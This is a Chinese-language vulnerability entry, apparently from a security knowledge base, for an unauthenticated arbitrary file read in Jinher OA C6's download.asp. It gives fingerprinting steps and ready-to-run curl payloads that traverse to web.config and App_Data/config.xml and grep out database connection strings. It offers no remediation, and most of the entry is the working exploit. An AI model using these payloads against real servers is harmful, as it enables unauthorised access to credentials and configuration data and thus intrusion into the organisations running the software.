---
title: 金和OA C6 download.asp 任意文件读取漏洞
severity: high
product: jinher-oa
versions: 金和OA C6
keywords: JINHER-FILE-READ, file_read, path_traversal, 无需认证, 国产, oa, 金和OA, Jinher, jinher-oa
entry: 确认目标为金和OA
verified: false
sources: WgpSec AboutSecurity · Vuln/web/jinher-oa/JINHER-FILE-READ.md
---

## 指纹

- 金和OA
- Jinher

## 漏洞描述

金和OA C6 的 download.asp 文件存在任意文件读取漏洞，filename 参数接受任意路径作为输入，攻击者无需认证即可通过路径穿越读取服务器上的 web.config 等敏感配置文件。

## 影响版本

- 金和OA C6

## 前置条件

- 无需认证
- 目标运行金和OA C6

## 利用步骤

1. 确认目标为金和OA
2. 通过 download.asp 的 filename 参数读取文件
3. 下载 web.config 获取数据库连接信息

## Payload

```bash
# 读取 web.config
curl -s "http://target/C6/Jhsoft.Web.module/testbill/dj/download.asp?filename=/c6/web.config"

# 尝试其他路径
curl -s "http://target/C6/Jhsoft.Web.module/testbill/dj/download.asp?filename=/c6/App_Data/config.xml"
```

## 验证方法

```bash
curl -s "http://target/C6/Jhsoft.Web.module/testbill/dj/download.asp?filename=/c6/web.config" | grep -i "connectionString\|appSettings\|configuration"
```

## 指纹确认

```bash
curl -s "http://target/" | grep -i "金和\|Jinher"
curl -s "http://target/C6/" -o /dev/null -w "%{http_code}"
```

## 参考

- 上游条目：WgpSec AboutSecurity `Vuln/web/jinher-oa/JINHER-FILE-READ.md`
